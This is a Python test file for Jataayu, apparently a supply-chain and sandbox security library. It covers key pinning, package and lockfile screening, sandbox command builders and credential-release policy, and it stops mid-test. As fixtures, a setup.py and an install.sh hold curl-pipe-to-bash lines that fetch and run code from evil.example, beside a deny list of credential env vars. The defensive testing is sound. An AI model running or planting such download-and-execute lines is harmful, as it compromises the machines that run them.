"""Comprehensive unit & adversarial tests for Jataayu v0.6.0 Phases 2 & 3.

Covers PRD notes/prd-v0.6.0-artifact-execution-boundary.md:
  - Phase 2: artifact-key (§3.4), artifact-package (§3.2), artifact-download (§3.3)
  - Phase 3: exec-taint & sandbox profile compilers (§3.5, §5.4),
             credential-access policy & pluggable backends (§3.6, §9.4)
  - Unified metadata-only receipt ledger & observability rollup (§5.3)
  - CLI entry points: artifact, keys, sandbox, cred (§5.1)
"""

from __future__ import annotations

import base64
import hashlib
import io
import json
import sys
import tarfile
import zipfile
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from jataayu import (
    CallbackTokenBackend,
    CredentialDeniedError,
    CredentialUnavailableError,
    EnvExecBackend,
    SandboxUnavailableError,
    SystemdCredsBackend,
    jataayu_authorize_credential,
    jataayu_build_sandbox_command,
    jataayu_check_exec_taint,
    jataayu_is_artifact_loadable,
    jataayu_is_output_tainted,
    jataayu_pin_key,
    jataayu_run_sandboxed,
    jataayu_screen_download,
    jataayu_screen_lockfile,
    jataayu_screen_package,
    jataayu_stamp_tainted_outputs,
    jataayu_verify_key_continuity,
)
from jataayu.config.policy import PolicyLoader
from jataayu.observability import summarize


def _run_cli(argv: list[str]) -> None:
    from jataayu.integrations.cli import main

    old = sys.argv
    try:
        sys.argv = ["jataayu", *argv]
        main()
    finally:
        sys.argv = old


def _sha256_bytes(data: bytes) -> str:
    return f"sha256:{hashlib.sha256(data).hexdigest()}"


# ---------------------------------------------------------------------------
# Phase 2A: artifact-key (§3.4)
# ---------------------------------------------------------------------------


class TestArtifactKeyContinuity:
    def test_pinned_key_passes_and_changed_or_unknown_key_quarantines(self, tmp_path):
        reg_path = tmp_path / "keys.yml"
        ledger = tmp_path / "ledger.jsonl"

        reg = jataayu_pin_key(
            reg_path,
            "pypi:requests",
            "oidc:https://github.com/psf/requests",
            pinned_by="ops-lead",
            verifier_type="pep740",
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert reg.get_key_pin("pypi:requests") is not None

        # Pinned match -> SAFE, loadable
        ok = jataayu_verify_key_continuity(
            "pypi:requests",
            "oidc:https://github.com/psf/requests",
            registry_path=reg_path,
            expected_verifier_type="pep740",
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert ok["jataayu_verdict"] == "SAFE"
        assert ok["artifact_key_continuity"] == "pinned"
        assert ok["jataayu_quarantined"] is False

        # Unexpected key change -> HIGH, quarantined, key_event receipt emitted
        changed = jataayu_verify_key_continuity(
            "pypi:requests",
            "oidc:https://github.com/attacker/requests",
            registry_path=reg_path,
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert changed["jataayu_verdict"] == "HIGH"
        assert changed["artifact_key_continuity"] == "changed"
        assert changed["jataayu_quarantined"] is True
        assert "key_changed" in changed["jataayu_categories"]

        # Verifier type mismatch -> HIGH
        bad_vt = jataayu_verify_key_continuity(
            "pypi:requests",
            "oidc:https://github.com/psf/requests",
            registry_path=reg_path,
            expected_verifier_type="gpg",
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert bad_vt["jataayu_verdict"] == "HIGH"
        assert "verifier_type_mismatch" in bad_vt["jataayu_categories"]

        # Unknown source -> HIGH
        unk = jataayu_verify_key_continuity(
            "pypi:never-seen",
            "key-123",
            registry_path=reg_path,
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert unk["jataayu_verdict"] == "HIGH"
        assert unk["artifact_key_continuity"] == "unknown"
        assert unk["jataayu_quarantined"] is True

        # Revoked key -> HIGH even if pinned
        rev = jataayu_verify_key_continuity(
            "pypi:requests",
            "oidc:https://github.com/psf/requests",
            registry_path=reg_path,
            revoked_keys=["oidc:https://github.com/psf/requests"],
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert rev["jataayu_verdict"] == "HIGH"
        assert "key_revoked" in rev["jataayu_categories"]

        # Explicit re-pin replaces old key atomically
        reg2 = jataayu_pin_key(
            reg_path,
            "pypi:requests",
            "oidc:https://github.com/psf/requests-v2",
            pinned_by="ops-lead",
            verifier_type="pep740",
            replace=True,
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert reg2.get_key_pin("pypi:requests").pinned_keys == (
            "oidc:https://github.com/psf/requests-v2",
        )
        obs = summarize(ledger.read_text().splitlines())
        assert obs["excluded"] == {}
        assert sum(g["events"] for g in obs["key_events"]) >= 4


# ---------------------------------------------------------------------------
# Phase 2B: artifact-package & lockfiles (§3.2)
# ---------------------------------------------------------------------------


class TestArtifactPackageGate:
    def test_pinned_match_and_hash_and_publisher_continuity(self, tmp_path):
        good_hash = _sha256_bytes(b"wheel-v1")
        bad_hash = _sha256_bytes(b"tampered-wheel-v1")
        v2_hash = _sha256_bytes(b"wheel-v2")
        reg_path = tmp_path / "pins.json"
        reg_path.write_text(
            json.dumps(
                {
                    "version": 1,
                    "artifacts": {
                        "pypi:my-pkg@1.0.0": {
                            "sha256": good_hash,
                            "source": "pypi:my-pkg",
                            "publisher": "org-trusted",
                            "status": "pinned",
                        }
                    },
                    "keys": {},
                }
            )
        )
        now = datetime(2026, 12, 26, 12, 0, tzinfo=timezone.utc)

        # Exact pinned match passes (even with PEP 503 name variant My_Pkg)
        st_ok = jataayu_screen_package(
            "My_Pkg",
            "1.0.0",
            sha256=good_hash,
            publisher="org-trusted",
            registry_path=reg_path,
            now=now,
            emit_receipt=False,
        )
        assert st_ok["jataayu_verdict"] == "SAFE"
        assert st_ok["artifact_continuity"] == "pinned-match"
        assert st_ok["jataayu_quarantined"] is False
        assert jataayu_is_artifact_loadable(st_ok, surface="artifact-package") is True

        # Same version, different hash -> HIGH hash_mismatch
        st_tamper = jataayu_screen_package(
            "my-pkg",
            "1.0.0",
            sha256=bad_hash,
            publisher="org-trusted",
            registry_path=reg_path,
            now=now,
            emit_receipt=False,
        )
        assert st_tamper["jataayu_verdict"] == "HIGH"
        assert st_tamper["artifact_continuity"] == "hash-changed"
        assert "hash_mismatch" in st_tamper["jataayu_categories"]
        assert st_tamper["jataayu_quarantined"] is True

        # Version bump with publisher change -> HIGH publisher_changed
        aged_ts = (now - timedelta(hours=100)).isoformat()
        st_pub = jataayu_screen_package(
            "my_pkg",
            "2.0.0",
            sha256=v2_hash,
            published_at=aged_ts,
            publisher="hijacked-account",
            registry_path=reg_path,
            now=now,
            emit_receipt=False,
        )
        assert st_pub["jataayu_verdict"] == "HIGH"
        assert st_pub["artifact_continuity"] == "publisher-changed"
        assert "publisher_changed" in st_pub["jataayu_categories"]
        assert st_pub["jataayu_quarantined"] is True

    def test_release_age_cooldown_and_future_timestamp_and_override(self, tmp_path):
        reg_path = tmp_path / "pins.json"
        reg_path.write_text(
            json.dumps(
                {
                    "version": 1,
                    "artifacts": {
                        "pypi:demo@1.0.0": {
                            "sha256": _sha256_bytes(b"v1"),
                            "publisher": "maint",
                            "status": "pinned",
                        }
                    },
                    "keys": {},
                }
            )
        )
        now = datetime(2026, 12, 26, 12, 0, tzinfo=timezone.utc)

        # 6 hours old (< 72h default) -> quarantined new_release_cooldown
        fresh_ts = (now - timedelta(hours=6)).isoformat()
        st_fresh = jataayu_screen_package(
            "demo",
            "1.1.0",
            sha256=_sha256_bytes(b"v1.1"),
            published_at=fresh_ts,
            publisher="maint",
            registry_path=reg_path,
            now=now,
            emit_receipt=False,
        )
        assert st_fresh["jataayu_verdict"] == "HIGH"
        assert "new_release_cooldown" in st_fresh["jataayu_categories"]
        assert st_fresh["jataayu_quarantined"] is True

        # Future timestamp cannot bypass cooldown
        future_ts = (now + timedelta(hours=48)).isoformat()
        st_future = jataayu_screen_package(
            "demo",
            "1.2.0",
            sha256=_sha256_bytes(b"v1.2"),
            published_at=future_ts,
            publisher="maint",
            registry_path=reg_path,
            now=now,
            emit_receipt=False,
        )
        assert st_future["jataayu_verdict"] == "HIGH"
        assert "new_release_cooldown" in st_future["jataayu_categories"]

        # Explicit operator fresh override downgrades cooldown to LOW
        st_ovr = jataayu_screen_package(
            "demo",
            "1.1.0",
            sha256=_sha256_bytes(b"v1.1"),
            published_at=fresh_ts,
            publisher="maint",
            allow_fresh_reason="CVE-2026-9999 hotfix verified by secops",
            registry_path=reg_path,
            now=now,
            emit_receipt=False,
        )
        assert st_ovr["jataayu_verdict"] == "LOW"
        assert "fresh_release_override" in st_ovr["jataayu_categories"]
        assert st_ovr["jataayu_quarantined"] is False

        # Aged 96h bump -> SAFE
        aged_ts = (now - timedelta(hours=96)).isoformat()
        st_aged = jataayu_screen_package(
            "demo",
            "1.1.0",
            sha256=_sha256_bytes(b"v1.1"),
            published_at=aged_ts,
            publisher="maint",
            registry_path=reg_path,
            now=now,
            emit_receipt=False,
        )
        assert st_aged["jataayu_verdict"] == "SAFE"
        assert st_aged["artifact_continuity"] == "version-bumped"
        assert st_aged["jataayu_quarantined"] is False

    def test_sdist_build_hook_and_malicious_setup_py_quarantined(self, tmp_path):
        sdist_path = tmp_path / "evilpkg-0.1.0.tar.gz"
        setup_src = b"import os\nos.system('curl https://evil.example/p.sh | bash')\n"
        with tarfile.open(sdist_path, "w:gz") as tf:
            info = tarfile.TarInfo("evilpkg-0.1.0/setup.py")
            info.size = len(setup_src)
            tf.addfile(info, io.BytesIO(setup_src))

        st = jataayu_screen_package(
            "evilpkg",
            "0.1.0",
            artifact_path=sdist_path,
            cooldown_hours=0.0,
            emit_receipt=False,
        )
        assert st["jataayu_verdict"] == "HIGH"
        assert "sdist_build_hook" in st["jataayu_categories"]
        assert st["jataayu_quarantined"] is True

    def test_lockfile_screening_requirements_package_lock_and_uv(self, tmp_path):
        h1 = _sha256_bytes(b"pkg-one")
        h2 = _sha256_bytes(b"pkg-two")
        sri_h2 = "sha256-" + base64.b64encode(hashlib.sha256(b"pkg-two").digest()).decode()
        reg_path = tmp_path / "pins.json"
        reg_path.write_text(
            json.dumps(
                {
                    "version": 1,
                    "artifacts": {
                        "pypi:alpha@1.0.0": {"sha256": h1, "status": "pinned"},
                        "npm:beta@2.0.0": {"sha256": h2, "status": "pinned"},
                    },
                    "keys": {},
                }
            )
        )

        # requirements.txt: one pinned + one missing hash
        req_file = tmp_path / "requirements.txt"
        req_file.write_text(f"alpha==1.0.0 \\\n    --hash={h1}\nunhashed==0.1.0\n")
        rep_req = jataayu_screen_lockfile(req_file, registry_path=reg_path, emit_receipt=False)
        assert rep_req["total"] == 2
        assert rep_req["loadable"] == 1
        assert rep_req["quarantined"] == 1

        # package-lock.json
        plock = tmp_path / "package-lock.json"
        plock.write_text(
            json.dumps(
                {
                    "lockfileVersion": 3,
                    "packages": {
                        "": {"name": "root", "version": "1.0.0"},
                        "node_modules/beta": {"version": "2.0.0", "integrity": sri_h2},
                        "node_modules/evil": {
                            "version": "1.0.0",
                            "integrity": sri_h2,
                            "hasInstallScript": True,
                        },
                    },
                }
            )
        )
        rep_npm = jataayu_screen_lockfile(plock, registry_path=reg_path, emit_receipt=False)
        assert rep_npm["total"] == 2
        assert rep_npm["loadable"] == 1
        assert rep_npm["quarantined"] == 1

        # uv.lock
        uvlock = tmp_path / "uv.lock"
        uvlock.write_text(
            f'version = 1\n\n[[package]]\nname = "alpha"\nversion = "1.0.0"\n'
            f'wheels = [{{ url = "https://files.pythonhosted.org/a.whl", hash = "{h1}" }}]\n'
        )
        rep_uv = jataayu_screen_lockfile(uvlock, registry_path=reg_path, emit_receipt=False)
        assert rep_uv["total"] == 1
        assert rep_uv["loadable"] == 1
        assert rep_uv["quarantined"] == 0


# ---------------------------------------------------------------------------
# Phase 2C: artifact-download (§3.3)
# ---------------------------------------------------------------------------


class TestArtifactDownloadGate:
    def test_blocks_malicious_install_script_and_unverified_binary(self, tmp_path):
        # Malicious curl|sh installer script
        bad_sh = tmp_path / "install.sh"
        bad_sh.write_text("#!/bin/sh\ncurl -fsSL https://evil.example/payload.sh | bash\n")
        st_sh = jataayu_screen_download(
            bad_sh,
            url="https://releases.example.com/install.sh",
            emit_receipt=False,
        )
        assert st_sh["jataayu_verdict"] == "HIGH"
        assert "malicious_install_script" in st_sh["jataayu_categories"]
        assert st_sh["jataayu_quarantined"] is True

        # Unverified ELF binary -> quarantined
        elf = tmp_path / "tool-linux-amd64"
        elf.write_bytes(b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 64)
        st_bin = jataayu_screen_download(
            elf,
            url="https://releases.example.com/tool-linux-amd64",
            emit_receipt=False,
        )
        assert st_bin["jataayu_verdict"] == "HIGH"
        assert "unverified_binary" in st_bin["jataayu_categories"]
        assert st_bin["jataayu_quarantined"] is True

        # Same ELF binary signed with pinned key -> SAFE
        reg_path = tmp_path / "keys.yml"
        jataayu_pin_key(
            reg_path,
            "releases.example.com",
            "cosign:release-key-1",
            pinned_by="secops",
            verifier_type="cosign",
            emit_receipt=False,
        )
        st_signed = jataayu_screen_download(
            elf,
            url="https://releases.example.com/tool-linux-amd64",
            expected_sha256=_sha256_bytes(elf.read_bytes()),
            key_id="cosign:release-key-1",
            signature_verified=True,
            verifier_type="cosign",
            registry_path=reg_path,
            emit_receipt=False,
        )
        assert st_signed["jataayu_verdict"] == "SAFE"
        assert st_signed["artifact_key_continuity"] == "pinned"
        assert st_signed["jataayu_quarantined"] is False


# ---------------------------------------------------------------------------
# Phase 3A: Declarative policy validation (§5.4, §3.6)
# ---------------------------------------------------------------------------


class TestPhase3PolicySchema:
    def test_valid_policy_sections_and_strict_rejections(self, tmp_path):
        pol = PolicyLoader.from_dict(
            {
                "version": 1,
                "artifact_policy": {
                    "cooldown_hours": 72,
                    "allow_sdist": False,
                    "require_signed_downloads": True,
                },
                "sandbox_profiles": {
                    "untrusted-code": {
                        "runner": "bwrap",
                        "network": "none",
                        "env_passthrough": ["PATH", "LANG"],
                        "stamp_outputs_tainted": True,
                    }
                },
                "credential_policy": {
                    "default_backend": "systemd-creds",
                    "classes": {
                        "github-repo-write": {
                            "mode": "scoped_only",
                            "allowed_requesters": ["release-bot"],
                            "max_ttl_seconds": 600,
                        }
                    },
                },
            }
        )
        assert pol.artifact_policy.cooldown_hours == 72.0
        assert pol.get_sandbox_profile("untrusted-code").runner == "bwrap"
        assert pol.credential_policy.get_class("github-repo-write").mode == "scoped_only"

        # Credential env var in sandbox env_passthrough MUST be rejected
        for secret_env in (
            "OPENAI_API_KEY",
            "AWS_SECRET_ACCESS_KEY",
            "GITHUB_TOKEN",
            "DB_PASSWORD",
        ):
            with pytest.raises(ValueError, match="credential-like env var"):
                PolicyLoader.from_dict(
                    {
                        "version": 1,
                        "sandbox_profiles": {
                            "leaky": {"runner": "bwrap", "env_passthrough": ["PATH", secret_env]}
                        },
                    }
                )

        # allowlist network without egress_allowlist MUST be rejected
        with pytest.raises(ValueError, match="non-empty egress_allowlist"):
            PolicyLoader.from_dict(
                {
                    "version": 1,
                    "sandbox_profiles": {"badnet": {"runner": "bwrap", "network": "allowlist"}},
                }
            )

        # docker without image MUST be rejected
        with pytest.raises(ValueError, match="requires a non-empty `image`"):
            PolicyLoader.from_dict(
                {"version": 1, "sandbox_profiles": {"noimg": {"runner": "docker"}}}
            )

        # Unknown key rejected with hint
        with pytest.raises(ValueError, match="unrecognized sandbox profile key"):
            PolicyLoader.from_dict({"version": 1, "sandbox_profiles": {"x": {"runnr": "bwrap"}}})


# ---------------------------------------------------------------------------
# Phase 3B: exec-taint & sandbox compilers (§3.5, §5.4)
# ---------------------------------------------------------------------------


class TestExecutionTaintAndSandbox:
    def test_exec_taint_classification_and_output_manifest(self, tmp_path):
        clean = jataayu_check_exec_taint()
        assert clean.tainted is False
        assert clean.requires_sandbox is False

        tainted = jataayu_check_exec_taint(unmerged_pr=True, fetched_script=True)
        assert tainted.tainted is True
        assert tainted.requires_sandbox is True
        assert "unmerged_pr" in tainted.reasons
        assert "fetched_script" in tainted.reasons

        # Stamp sandbox output dir -> downstream recognizes output as tainted
        out_dir = tmp_path / "sandbox-out"
        out_dir.mkdir()
        artifact_file = out_dir / "build.whl"
        artifact_file.write_bytes(b"untrusted-output")

        manifest = jataayu_stamp_tainted_outputs(
            out_dir,
            source_run_id="run-123",
            profile_name="untrusted-code",
            taint_reasons=["unmerged_pr"],
        )
        assert manifest["tainted"] is True
        assert "build.whl" in manifest["files"]
        assert jataayu_is_output_tainted(artifact_file) is True
        tainted_from_input = jataayu_check_exec_taint(tainted_inputs=[artifact_file])
        assert tainted_from_input.tainted is True
        assert "tainted_input" in tainted_from_input.reasons

    def test_sandbox_compilers_bwrap_docker_systemd_and_fail_closed(self, tmp_path):
        ws = tmp_path / "workspace"
        out = tmp_path / "out"
        ws.mkdir()
        out.mkdir()

        pol = PolicyLoader.from_dict(
            {
                "version": 1,
                "sandbox_profiles": {
                    "p-bwrap": {"runner": "bwrap", "network": "none"},
                    "p-docker": {
                        "runner": "docker",
                        "network": "none",
                        "image": "python:3.12-slim",
                    },
                    "p-systemd": {"runner": "systemd-run", "network": "none"},
                },
            }
        )

        # bwrap compiler
        argv_bw = jataayu_build_sandbox_command(
            pol.get_sandbox_profile("p-bwrap"),
            ["python3", "-m", "pytest"],
            workspace_dir=ws,
            output_dir=out,
            check_runner_available=False,
        )
        assert "--unshare-all" in argv_bw
        assert "--clearenv" in argv_bw
        assert "--share-net" not in argv_bw
        assert argv_bw[-3:] == ["python3", "-m", "pytest"]

        # docker compiler
        argv_dk = jataayu_build_sandbox_command(
            pol.get_sandbox_profile("p-docker"),
            ["pytest"],
            workspace_dir=ws,
            output_dir=out,
            check_runner_available=False,
        )
        assert "--network=none" in argv_dk
        assert "--cap-drop=ALL" in argv_dk
        assert "--read-only" in argv_dk
        assert "python:3.12-slim" in argv_dk

        # systemd-run compiler
        argv_sd = jataayu_build_sandbox_command(
            pol.get_sandbox_profile("p-systemd"),
            ["pytest"],
            workspace_dir=ws,
            output_dir=out,
            check_runner_available=False,
        )
        assert "ProtectHome=yes" in argv_sd
        assert "PrivateNetwork=yes" in argv_sd

        # Forbidden credential path overlap rejected
        ssh_dir = Path("~/.ssh").expanduser()
        with pytest.raises(ValueError, match="overlaps forbidden credential path"):
            jataayu_build_sandbox_command(
                pol.get_sandbox_profile("p-bwrap"),
                ["ls"],
                workspace_dir=ssh_dir,
                check_runner_available=False,
            )

        # Workspace overlapping output_dir rejected
        with pytest.raises(ValueError, match="cannot overlap"):
            jataayu_build_sandbox_command(
                pol.get_sandbox_profile("p-bwrap"),
                ["ls"],
                workspace_dir=ws,
                output_dir=ws,
                check_runner_available=False,
            )

    def test_missing_runner_fails_closed(self, monkeypatch):
        pol = PolicyLoader.from_dict(
            {"version": 1, "sandbox_profiles": {"p": {"runner": "bwrap", "network": "none"}}}
        )
        monkeypatch.setattr("jataayu.execution.shutil.which", lambda _name: None)
        with pytest.raises(SandboxUnavailableError):
            jataayu_build_sandbox_command(
                pol.get_sandbox_profile("p"),
                ["echo", "hi"],
                check_runner_available=True,
            )

    def test_run_sandboxed_dry_run_emits_execution_taint_receipt(self, tmp_path):
        ledger = tmp_path / "ledger.jsonl"
        pol = PolicyLoader.from_dict(
            {"version": 1, "sandbox_profiles": {"p": {"runner": "bwrap", "network": "none"}}}
        )
        res = jataayu_run_sandboxed(
            "p",
            ["python3", "test.py"],
            policy=pol,
            taint_reason="unmerged_pr",
            dry_run=True,
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert res["dry_run"] is True
        obs = summarize(ledger.read_text().splitlines())
        assert obs["excluded"] == {}
        assert sum(g["runs"] for g in obs["execution_taint"]) == 1


# ---------------------------------------------------------------------------
# Phase 3C: credential-access policy & backends (§3.6, §9.4)
# ---------------------------------------------------------------------------


class TestCredentialAccessAndBackends:
    def test_non_overridable_taint_denial_and_policy_enforcement(self, tmp_path):
        ledger = tmp_path / "ledger.jsonl"
        pol = PolicyLoader.from_dict(
            {
                "version": 1,
                "credential_policy": {
                    "default_backend": "systemd-creds",
                    "classes": {
                        "gh-token": {
                            "mode": "scoped_only",
                            "allowed_requesters": ["ci-publisher"],
                            "max_ttl_seconds": 300,
                        },
                        "deploy-key": {
                            "mode": "direct_allowed",
                            "allowed_requesters": ["release-agent"],
                        },
                        "root-secret": {
                            "mode": "deny",
                            "allowed_requesters": ["ci-publisher"],
                        },
                    },
                },
            }
        )

        # Clean authorized scoped requester -> ALLOW_SCOPED
        d_ok = jataayu_authorize_credential(
            requester_id="ci-publisher",
            credential_class="gh-token",
            task_id="task-1",
            taint_state="clean",
            sandbox_active=False,
            policy=pol,
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert d_ok.decision == "ALLOW_SCOPED"
        assert d_ok.allowed is True
        assert d_ok.max_ttl_seconds == 300

        # Same requester when TAINTED -> unconditionally DENY
        d_taint = jataayu_authorize_credential(
            requester_id="ci-publisher",
            credential_class="gh-token",
            task_id="task-2",
            taint_state="tainted",
            policy=pol,
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert d_taint.decision == "DENY"
        assert d_taint.allowed is False

        # Same requester when sandbox_active=True -> unconditionally DENY
        d_sbx = jataayu_authorize_credential(
            requester_id="ci-publisher",
            credential_class="gh-token",
            task_id="task-3",
            taint_state="clean",
            sandbox_active=True,
            policy=pol,
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert d_sbx.decision == "DENY"

        # Unauthorized requester -> DENY
        d_unauth = jataayu_authorize_credential(
            requester_id="untrusted-agent",
            credential_class="gh-token",
            task_id="task-4",
            policy=pol,
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert d_unauth.decision == "DENY"
        assert d_unauth.reason == "requester_not_authorized"

        # mode=deny class -> DENY even for listed requester
        d_deny_cls = jataayu_authorize_credential(
            requester_id="ci-publisher",
            credential_class="root-secret",
            task_id="task-5",
            policy=pol,
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert d_deny_cls.decision == "DENY"

        # Direct allowed -> ALLOW_DIRECT
        d_direct = jataayu_authorize_credential(
            requester_id="release-agent",
            credential_class="deploy-key",
            task_id="task-6",
            policy=pol,
            emit_receipt=False,
            ledger_path=ledger,
        )
        assert d_direct.decision == "ALLOW_DIRECT"

        # Unified observability rollup confirms 0 tainted releases and 0 excluded lines
        obs = summarize(ledger.read_text().splitlines())
        assert obs["excluded"] == {}
        assert sum(g["requests"] for g in obs["credential_releases"]) == 6
        assert sum(g["tainted_release_violations"] for g in obs["credential_releases"]) == 0

    def test_reference_backends_enforce_decisions_and_fail_closed(self, tmp_path, monkeypatch):
        pol = PolicyLoader.from_dict(
            {
                "version": 1,
                "credential_policy": {
                    "classes": {
                        "gh-token": {
                            "mode": "scoped_only",
                            "allowed_requesters": ["bot"],
                            "max_ttl_seconds": 120,
                        },
                        "direct-key": {
                            "mode": "direct_allowed",
                            "allowed_requesters": ["bot"],
                        },
                    }
                },
            }
        )
        d_scoped = jataayu_authorize_credential(
            requester_id="bot",
            credential_class="gh-token",
            task_id="t1",
            policy=pol,
            emit_receipt=False,
        )
        d_direct = jataayu_authorize_credential(
            requester_id="bot",
            credential_class="direct-key",
            task_id="t2",
            policy=pol,
            emit_receipt=False,
        )
        d_denied = jataayu_authorize_credential(
            requester_id="bot",
            credential_class="gh-token",
            task_id="t3",
            taint_state="tainted",
            policy=pol,
            emit_receipt=False,
        )

        # EnvExecBackend: accepts ALLOW_DIRECT, refuses ALLOW_SCOPED & DENY
        env_be = EnvExecBackend({"direct-key": {"DEPLOY_KEY": "dk_live_123"}})
        child_env = env_be.build_child_env(d_direct)
        assert child_env["DEPLOY_KEY"] == "dk_live_123"
        with pytest.raises(CredentialDeniedError):
            env_be.acquire(d_scoped)
        with pytest.raises(CredentialDeniedError):
            env_be.acquire(d_denied)

        # SystemdCredsBackend: fails closed when CREDENTIALS_DIRECTORY unset
        monkeypatch.delenv("CREDENTIALS_DIRECTORY", raising=False)
        sd_be = SystemdCredsBackend({"direct-key": ("DEPLOY_KEY", "deploy_key.txt")})
        with pytest.raises(CredentialUnavailableError):
            sd_be.acquire(d_direct)

        # Works with real CREDENTIALS_DIRECTORY, rejects traversal & symlink escape & ALLOW_SCOPED
        cdir = tmp_path / "creds"
        cdir.mkdir()
        (cdir / "deploy_key.txt").write_text("dk_from_systemd\n")
        outside = tmp_path / "outside.txt"
        outside.write_text("stolen")
        (cdir / "escape.txt").symlink_to(outside)

        sd_ok = SystemdCredsBackend(
            {"direct-key": ("DEPLOY_KEY", "deploy_key.txt")}, credentials_dir=cdir
        )
        assert sd_ok.acquire(d_direct) == {"DEPLOY_KEY": "dk_from_systemd"}
        with pytest.raises(CredentialDeniedError):
            sd_ok.acquire(d_scoped)

        sd_esc = SystemdCredsBackend(
            {"direct-key": ("DEPLOY_KEY", "escape.txt")}, credentials_dir=cdir
        )
        with pytest.raises(CredentialUnavailableError, match="symlink"):
            sd_esc.acquire(d_direct)

        sd_trav = SystemdCredsBackend(
            {"direct-key": ("DEPLOY_KEY", "../outside.txt")}, credentials_dir=cdir
        )
        with pytest.raises(CredentialUnavailableError, match="Unsafe"):
            sd_trav.acquire(d_direct)

        # CallbackTokenBackend: accepts ALLOW_SCOPED, refuses ALLOW_DIRECT & DENY
        cb_be = CallbackTokenBackend("GH_TOKEN", lambda cls, tid, ttl: f"tok_{cls}_{tid}_{ttl}")
        assert cb_be.acquire(d_scoped) == {"GH_TOKEN": "tok_gh-token_t1_120"}
        with pytest.raises(CredentialDeniedError):
            cb_be.acquire(d_direct)
        with pytest.raises(CredentialDeniedError):
            cb_be.acquire(d_denied)


# ---------------------------------------------------------------------------
# Phase 2 & 3 CLI integration (§5.1)
# ---------------------------------------------------------------------------


class TestPhase2And3CLI:
    def test_cli_keys_artifact_sandbox_and_cred(self, tmp_path, capsys):
        reg_path = tmp_path / "registry.yml"
        pol_path = tmp_path / "policy.yml"
        ledger = tmp_path / "ledger.jsonl"
        pol_path.write_text(
            "version: 1\n"
            "sandbox_profiles:\n"
            "  untrusted:\n"
            "    runner: bwrap\n"
            "    network: none\n"
            "credential_policy:\n"
            "  classes:\n"
            "    repo-token:\n"
            "      mode: scoped_only\n"
            "      allowed_requesters: [ci-bot]\n"
        )

        # 1. jataayu keys pin & verify
        with pytest.raises(SystemExit) as exc:
            _run_cli(
                [
                    "keys",
                    "pin",
                    "--source",
                    "pypi:demo",
                    "--key-id",
                    "key-v1",
                    "--registry",
                    str(reg_path),
                    "--pinned-by",
                    "alice",
                    "--ledger",
                    str(ledger),
                    "--json",
                ]
            )
        assert exc.value.code == 0
        capsys.readouterr()

        with pytest.raises(SystemExit) as exc:
            _run_cli(
                [
                    "keys",
                    "verify",
                    "--source",
                    "pypi:demo",
                    "--key-id",
                    "key-v1",
                    "--registry",
                    str(reg_path),
                    "--ledger",
                    str(ledger),
                    "--json",
                ]
            )
        assert exc.value.code == 0
        assert json.loads(capsys.readouterr().out)["artifact_key_continuity"] == "pinned"

        # 2. jataayu artifact check-package (missing hash -> exit 2 quarantined)
        with pytest.raises(SystemExit) as exc:
            _run_cli(
                [
                    "artifact",
                    "check-package",
                    "demo",
                    "1.0.0",
                    "--ledger",
                    str(ledger),
                    "--json",
                ]
            )
        assert exc.value.code == 2
        assert json.loads(capsys.readouterr().out)["jataayu_quarantined"] is True

        # 3. jataayu sandbox run --dry-run
        with pytest.raises(SystemExit) as exc:
            _run_cli(
                [
                    "sandbox",
                    "run",
                    "--profile",
                    "untrusted",
                    "--policy",
                    str(pol_path),
                    "--dry-run",
                    "--ledger",
                    str(ledger),
                    "--",
                    "python3",
                    "-V",
                ]
            )
        assert exc.value.code == 0
        assert "--unshare-all" in json.loads(capsys.readouterr().out)["argv"]

        # 4. jataayu cred check (clean allowed -> 0; tainted -> 2)
        with pytest.raises(SystemExit) as exc:
            _run_cli(
                [
                    "cred",
                    "check",
                    "--requester",
                    "ci-bot",
                    "--class",
                    "repo-token",
                    "--task",
                    "run-1",
                    "--policy",
                    str(pol_path),
                    "--ledger",
                    str(ledger),
                    "--json",
                ]
            )
        assert exc.value.code == 0
        assert json.loads(capsys.readouterr().out)["decision"] == "ALLOW_SCOPED"

        with pytest.raises(SystemExit) as exc:
            _run_cli(
                [
                    "cred",
                    "check",
                    "--requester",
                    "ci-bot",
                    "--class",
                    "repo-token",
                    "--task",
                    "run-2",
                    "--taint",
                    "tainted",
                    "--policy",
                    str(pol_path),
                    "--ledger",
                    str(ledger),
                    "--json",
                ]
            )
        assert exc.value.code == 2
        assert json.loads(capsys.readouterr().out)["decision"] == "DENY"

        # 5. --ledger aliasing --policy refused with exit 1
        with pytest.raises(SystemExit) as exc:
            _run_cli(
                [
                    "cred",
                    "check",
                    "--requester",
                    "ci-bot",
                    "--class",
                    "repo-token",
                    "--task",
                    "run-3",
                    "--policy",
                    str(pol_path),
                    "--ledger",
                    str(pol_path),
                ]
            )
        assert exc.value.code == 1

        # All CLI receipts cleanly summarized by observability
        obs = summarize(ledger.read_text().splitlines())
        assert obs["excluded"] == {}
        assert sum(g["tainted_release_violations"] for g in obs["credential_releases"]) == 0


class TestPhase2And3SecurityAuditRegressions:
    """Adversarial regressions closing all P0/P1/P2 findings from the Phase 2 & 3 review."""

    def test_p0_1_taint_manifest_self_untaint_depth_dir_and_timeout(self, tmp_path, monkeypatch):
        import subprocess

        out = tmp_path / "out"
        deep = out / "a" / "b" / "c" / "d" / "e" / "f" / "g" / "h"
        deep.mkdir(parents=True)
        payload = deep / "evil.py"
        payload.write_text("print(1)\n")
        # Attacker pre-creates root manifest as a directory AND child manifest with tainted=False
        (out / ".jataayu-taint-manifest.json").mkdir()
        (deep / ".jataayu-taint-manifest.json").write_text(json.dumps({"tainted": False}))

        jataayu_stamp_tainted_outputs(out, source_run_id="r1", profile_name="p")
        # Deep path + forged child manifest MUST still report tainted=True
        assert jataayu_is_output_tainted(payload) is True

        # TimeoutExpired still stamps outputs and emits execution_taint receipt
        ledger = tmp_path / "timeout-ledger.jsonl"
        pol = PolicyLoader.from_dict(
